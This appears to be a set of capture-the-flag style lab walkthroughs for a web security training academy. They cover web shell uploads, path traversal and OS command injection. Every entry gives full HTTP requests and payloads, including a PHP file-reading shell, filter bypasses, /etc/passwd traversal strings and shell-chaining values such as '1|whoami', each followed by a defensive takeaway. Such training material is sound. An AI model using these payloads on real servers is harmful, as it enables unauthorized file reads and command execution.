### [PS-FU-01] Remote code execution via web shell upload

**Scenario:** The application provides an avatar image upload feature (`wiener:peter`) with no validation on uploaded filenames, file types, or contents before storing files on the server's filesystem. Because uploaded files are saved in a web-accessible directory where PHP scripts are executed by the server, uploading a PHP web shell lets you read `/home/carlos/secret` and solve the lab.

**Solution:**

1. Log in as `wiener` (`wiener:peter`) with Burp Suite proxying traffic, upload a normal image as your avatar, and return to the account page so the avatar loads.
2. In Burp **Proxy > HTTP history**, filter by **Images** (or locate the avatar `GET` request) and send it to Repeater to confirm the upload path (`GET /files/avatars/<filename>`):

```http
GET /files/avatars/avatar.jpg HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

3. Create a PHP file named `exploit.php` that reads `/home/carlos/secret`, and upload it through the avatar upload function:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

4. In Burp Repeater, update the request path to `/files/avatars/exploit.php` and send the request so the server executes the script and returns the secret in the response body, then submit it in the lab banner:

```http
GET /files/avatars/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Unrestricted file uploads combined with execution permissions in the storage directory allow attackers to deploy server-side web shells and achieve remote code execution. Validate file types using strict allowlists, store uploads outside the web root or disable script execution in upload directories, and serve user files safely.

---

### [PS-FU-02] Web shell upload via Content-Type restriction bypass

**Scenario:** The application's avatar upload function validates uploaded files solely by checking the `Content-Type` header in the `multipart/form-data` request (allowing image MIME types such as `image/jpeg` or `image/png`) without inspecting the actual file contents or enforcing an extension allowlist. By intercepting the upload request and spoofing the `Content-Type` header to `image/jpeg`, a PHP web shell can be uploaded to `/files/avatars/` and executed to read `/home/carlos/secret`.

**Solution:**

1. Log in as `wiener` (`wiener:peter`) with Burp Suite proxying traffic, upload a legitimate image as your avatar, and confirm its storage path (`/files/avatars/<filename>`) in **Proxy > HTTP history**.
2. Create a PHP file named `exploit.php` that reads `/home/carlos/secret`, and upload it through the avatar upload form—observing that the server initially rejects the upload because the browser sends `Content-Type: application/x-php` (or `application/octet-stream`):

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

3. Locate the rejected `POST /my-account/avatar` request in **Proxy > HTTP history**, send it to Repeater, and modify the `Content-Type` header of the `avatar` multipart part from `application/x-php` to `image/jpeg`, then send the request:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary12345

------WebKitFormBoundary12345
Content-Disposition: form-data; name="avatar"; filename="exploit.php"
Content-Type: image/jpeg

<?php echo file_get_contents('/home/carlos/secret'); ?>
------WebKitFormBoundary12345--

```

4. Request `/files/avatars/exploit.php` in Burp Repeater (or your browser) to execute the uploaded script, read `/home/carlos/secret` from the response body, and submit the solution:

```http
GET /files/avatars/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Trusting client-supplied `Content-Type` headers is ineffective because MIME headers in `multipart/form-data` requests are trivial to forge. Validate uploaded files on the server by checking magic bytes/file signatures, enforcing strict file extension allowlists, renaming uploaded files, and disabling script execution in upload directories.

---

### [PS-FU-03] Web shell upload via path traversal

**Scenario:** The avatar upload feature (`wiener:peter`) stores uploaded files in `/files/avatars/` where script execution is blocked, so requesting `/files/avatars/exploit.php` returns plain text rather than executing PHP. However, the server processes path traversal sequences in the `filename` attribute after stripping raw `../` sequences—allowing URL-encoded traversal (`..%2fexploit.php`) to write the file into the parent `/files/` directory where execution is permitted and read `/home/carlos/secret`.

**Solution:**

1. Log in as `wiener` (`wiener:peter`), upload a normal image as your avatar, return to your account page, and locate the `GET /files/avatars/<image>` and `POST /my-account/avatar` requests in Burp **Proxy > HTTP history**, sending both to Repeater.
2. Upload a PHP file named `exploit.php` that outputs `/home/carlos/secret`, then request `/files/avatars/exploit.php` in Repeater to confirm the server serves the raw PHP source as plain text instead of executing it:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

3. In the `POST /my-account/avatar` Repeater tab, change `filename="exploit.php"` to `filename="../exploit.php"` and observe that the response reports `avatars/exploit.php` (indicating `../` was stripped), then URL-encode the forward slash as `filename="..%2fexploit.php"` and send:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary12345

------WebKitFormBoundary12345
Content-Disposition: form-data; name="avatar"; filename="..%2fexploit.php"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------WebKitFormBoundary12345--

```

4. Request `/files/exploit.php` (or `/files/avatars/..%2fexploit.php`) in Burp Repeater so the server executes the script from `/files/` and returns Carlos's secret in the response body, then submit it in the lab banner:

```http
GET /files/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Restricting execution only in a specific upload folder fails if path traversal lets files land in a parent or less-restricted directory. Canonicalize and validate filenames safely (or generate server-side filenames), block traversal sequences across all upload paths, and enforce execution restrictions across the entire upload storage tree.

---

### [PS-FU-04] Web shell upload via extension blacklist bypass

**Scenario:** The avatar upload feature (`wiener:peter`) uses an extension blacklist that blocks `.php` but allows `.htaccess` on Apache. By uploading an `.htaccess` file that maps a custom extension (such as `.phtml` or `.php3`) to PHP execution, you can upload and run a web shell to read `/home/carlos/secret`.

**Solution:**

1. Log in as `wiener` (`wiener:peter`), upload a normal image as your avatar, and check **Proxy > HTTP history** to confirm the upload path (`/files/avatars/<filename>`) and send the `POST /my-account/avatar` request to Repeater.
2. Upload a PHP file named `exploit.php` that reads `/home/carlos/secret` and observe that the application rejects `.php` uploads:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

3. In Repeater's `POST /my-account/avatar` tab, change `filename="exploit.php"` to `filename=".htaccess"`, set its `Content-Type` to `text/plain`, and set the body to map a custom extension (such as `.l33t`) to PHP execution:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary12345

------WebKitFormBoundary12345
Content-Disposition: form-data; name="avatar"; filename=".htaccess"
Content-Type: text/plain

AddType application/x-httpd-php .l33t
------WebKitFormBoundary12345--

```

4. Change `filename=".htaccess"` back to `filename="exploit.l33t"` (with the PHP payload in the body), send the upload, and then request `/files/avatars/exploit.l33t` in Repeater to read `/home/carlos/secret` from the response body:

```http
GET /files/avatars/exploit.l33t HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Extension blacklists fail when attackers can upload server configuration files like `.htaccess` to remap custom extensions to active script handlers. Use a strict server-side allowlist of safe file extensions, block configuration file uploads, and disable script execution in upload directories.

---

### [PS-FU-05] Web shell upload via obfuscated file extension

**Scenario:** The application's avatar upload feature (`wiener:peter`) blocks direct `.php` uploads using an extension blacklist, but a parser or string-handling discrepancy lets an obfuscated filename bypass validation while still resolving as a PHP script on the backend (`exploit.php%00.jpg` truncates after the null byte in low-level filename handling). Uploading this filename to `/files/avatars/` lets you execute the PHP payload and read `/home/carlos/secret`.

**Solution:**

1. Log in as `wiener` (`wiener:peter`) with Burp Suite proxying traffic, upload a normal image as your avatar, and send the `GET /files/avatars/<image>` and `POST /my-account/avatar` requests from **Proxy > HTTP history** to Repeater.
2. Attempt uploading a PHP file named `exploit.php` that reads `/home/carlos/secret`, confirming the upload is rejected due to the blocked extension:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

3. In the `POST /my-account/avatar` Repeater tab, change `filename="exploit.php"` to `filename="exploit.php%00.jpg"` so the trailing `.jpg` passes extension checks while the null byte (`%00`) truncates the filename during backend processing:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary12345

------WebKitFormBoundary12345
Content-Disposition: form-data; name="avatar"; filename="exploit.php%00.jpg"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------WebKitFormBoundary12345--

```

4. Request `/files/avatars/exploit.php` in Burp Repeater so the server executes the uploaded script, read `/home/carlos/secret` from the response body, and submit it in the lab banner:

```http
GET /files/avatars/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** String-parsing mismatches between validation logic and filesystem/execution handlers let obfuscated filenames (such as null-byte truncation or trailing/extra extensions) slip past blacklists. Enforce strict allowlists on normalized filenames, generate safe random storage names server-side, and disable script execution in upload directories.

---

### [PS-PT-01] File path traversal, simple case

**Scenario:** The application's product image endpoint (`GET /image?filename=<file>`) reads files from a base image directory on disk by directly appending user input without validation or path canonicalization. Stepping up parent directories in the `filename` parameter lets the server resolve paths outside the intended image folder and return arbitrary files such as `/etc/passwd`.

**Solution:**

1. Browse the shop application with Burp Suite proxying traffic, and locate a `GET /image?filename=...` request in **Proxy > HTTP history** (ensuring image requests are not hidden by the display filter).
2. Send the image request to Burp Repeater and modify the `filename` query parameter to traverse up from the image directory to the filesystem root and read `/etc/passwd`:

```http
GET /image?filename=<conceptual_placeholder> HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

3. Observe how the backend concatenates `filename` onto its image folder path and resolves the resulting path on disk:

```text
/var/www/images/<conceptual_placeholder>

```

4. Inspect the response body in Repeater to confirm the contents of `/etc/passwd` are returned, completing the lab.

> **Key Takeaway:** Passing unvalidated user input into filesystem operations allows callers to escape the intended base directory and read sensitive files. Defensively, validate input against a strict allowlist and canonicalize the resolved path to verify it remains inside the expected base directory.

---

### [PS-PT-02] File path traversal, traversal sequences stripped non-recursively

**Scenario:** The image endpoint (`GET /image?filename=<file>`) strips `../` sequences once without re-applying the filter, letting nested sequences form valid traversal paths after removal and read `/etc/passwd`.

**Solution:**

1. Locate a `GET /image?filename=...` request in Burp **Proxy > HTTP history** and send it to Repeater.
2. Set `filename` to nested traversal sequences (`....//....//....//etc/passwd`) and send the request:

```http
GET /image?filename=....//....//....//etc/passwd HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

3. Observe how single-pass removal of `../` leaves a valid traversal path to `/etc/passwd`:

```text
/var/www/images/....//....//....//etc/passwd -> /etc/passwd

```

4. Check the Repeater response body to verify `/etc/passwd` is returned.

> **Key Takeaway:** Single-pass string stripping fails when nested sequences reform valid traversal paths after removal. Canonicalize paths after decoding and confirm the resolved path stays inside the allowed directory.

---

### [PS-PT-03] File path traversal, traversal sequences stripped with superfluous URL-decode

**Scenario:** The image endpoint (`GET /image?filename=<file>`) blocks traversal sequences in the input and then performs an extra URL-decode before accessing the file on disk. Double-encoding the slash (`%252f`) lets the value bypass the filter check and decode into a traversal path during subsequent decoding to read `/etc/passwd`.

**Solution:**

1. Locate a `GET /image?filename=...` request in Burp **Proxy > HTTP history** and send it to Repeater.
2. Set `filename` to `..%252f..%252f..%252fetc/passwd` and send the request:

```http
GET /image?filename=..%252f..%252f..%252fetc/passwd HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

3. Observe how decoding resolves the double-encoded slashes into directory traversal before file access:

```text
/var/www/images/..%252f..%252f..%252fetc/passwd -> /etc/passwd

```

4. Inspect the Repeater response body to confirm `/etc/passwd` is returned.

> **Key Takeaway:** Validating input before an extra decoding pass allows encoded characters to evade checks and resolve into traversal sequences afterward. Normalize and canonicalize paths after decoding, enforce an allowlist, and verify the resolved path remains inside the base directory.

---

### [PS-PT-04] File path traversal, validation of start of path

**Scenario:** The image endpoint (`GET /image?filename=<file>`) checks that the supplied `filename` begins with an expected base folder path (`/var/www/images`) before reading the file from disk, without preventing directory traversal inside the value. Prepending `/var/www/images/` followed by `../` sequences satisfies the prefix check while traversing up to `/etc/passwd`.

**Solution:**

1. Locate a `GET /image?filename=...` request in Burp **Proxy > HTTP history** and send it to Repeater.
2. Set `filename` to `/var/www/images/../../../etc/passwd` and send the request:

```http
GET /image?filename=/var/www/images/../../../etc/passwd HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

3. Observe how the prefix check passes while path resolution steps out to `/etc/passwd`:

```text
/var/www/images/../../../etc/passwd -> /etc/passwd

```

4. Check the Repeater response body to verify `/etc/passwd` is returned.

> **Key Takeaway:** Checking only the start of a path does not prevent escaping a directory when `../` segments remain allowed. Canonicalize the full resolved path and verify it starts with the intended base directory after normalization.

---

### [PS-PT-05] File path traversal, validation of file extension with null byte bypass

**Scenario:** The image endpoint (`GET /image?filename=<file>`) requires the supplied filename to end with an expected image extension (such as `.png` or `.jpg`), but passes the path to a lower-level file API where a null byte (`%00`) terminates the string early. Appending `%00.png` after `../../../etc/passwd` satisfies the extension check while truncating the filename to `/etc/passwd` when opened on disk.

**Solution:**

1. Locate a `GET /image?filename=...` request in Burp **Proxy > HTTP history** and send it to Repeater.
2. Set `filename` to `../../../etc/passwd%00.png` and send the request:

```http
GET /image?filename=../../../etc/passwd%00.png HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

3. Observe how the extension check sees `.png` while null-byte truncation opens `/etc/passwd`:

```text
/var/www/images/../../../etc/passwd%00.png -> /etc/passwd

```

4. Check the Repeater response body to verify `/etc/passwd` is returned.

> **Key Takeaway:** Suffix checks on strings containing null bytes fail when underlying APIs treat `%00` as a string terminator. Validate filenames against a strict allowlist, reject null bytes, and canonicalize paths before file access.

---

### [PS-CMDi-01] OS command injection, simple case

**Scenario:** The product stock checker passes `productId` and `storeId` into a shell command without sanitization and returns raw command output in the response.

**Solution:**

1. Click **Check stock** on a product page and send the `POST /product/stock` request from Burp **Proxy > HTTP history** to Repeater.
2. Set `storeId` to `1|whoami` (a shell pipe chaining an inspection command) and send the request:

```http
POST /product/stock HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

productId=1&storeId=1|whoami

```

3. Observe how the shell executes the chained command after the stock lookup:

```text
stockreport.pl 1 1|whoami

```

4. Check the Repeater response body to read the current OS username and solve the lab.

> **Key Takeaway:** Passing unvalidated input into OS shells allows arbitrary command execution. Avoid shell invocation when possible, and enforce strict allowlists or safe APIs when executing system tasks.

---

### [PS-CMDi-02] Blind OS command injection with time delays

**Scenario:** The feedback submission feature passes user-supplied fields (`name`, `email`, `subject`, `message`) into an OS shell command without returning command output in the HTTP response. Injecting a time-delay command into a parameter causes a measurable response delay that confirms blind OS command execution.

**Solution:**

1. Submit a test message on the feedback form and send the captured `POST /feedback/submit` request from Burp **Proxy > HTTP history** to Repeater.
2. Inject a shell separator and a 10-second sleep command into the `email` parameter (`& ping -c 10 127.0.0.1 &` or URL-encoded `&+ping+-c+10+127.0.0.1+&`) and send the request:

```http
POST /feedback/submit HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

csrf=test-token&name=test&email=test%40example.com+%26+ping+-c+10+127.0.0.1+%26&subject=test&message=test

```

3. Observe how the shell executes the injected delay command in the background alongside the feedback handler:

```text
... email test@example.com & ping -c 10 127.0.0.1 & ...

```

4. Check the Repeater response timer to confirm an approximate 10-second delay, completing the lab.

> **Key Takeaway:** Blind OS command injection can be inferred from response timing even when output is suppressed. Avoid shell execution with untrusted input and use parameterized system APIs with strict input validation.

---

### [PS-CMDi-03] Blind OS command injection with output redirection

**Scenario:** The feedback submission feature passes user input into a shell command without returning output directly in the response, while the web-accessible `/var/www/images/` directory is writable and serves product catalog images. Redirecting command output into a file inside `/var/www/images/` lets you retrieve the result via the image loading endpoint.

**Solution:**

1. Submit a test feedback entry and send the captured `POST /feedback/submit` request from Burp **Proxy > HTTP history** to Repeater.
2. Modify the `email` parameter to redirect command output into `/var/www/images/output.txt` (`||whoami>/var/www/images/output.txt||`) and send the request:

```http
POST /feedback/submit HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

csrf=test-token&name=test&email=||whoami>/var/www/images/output.txt||&subject=test&message=test

```

3. Locate a product image request (`GET /image?filename=...`) in Repeater or HTTP history, set `filename` to `output.txt`, and send the request:

```http
GET /image?filename=output.txt HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

4. Inspect the response body to read the output of the command and complete the lab.

> **Key Takeaway:** Blind command execution can be exfiltrated through writable web-accessible directories when direct command output is suppressed. Avoid shell invocation with untrusted input, enforce strict allowlists, and restrict write permissions inside web-served directories.
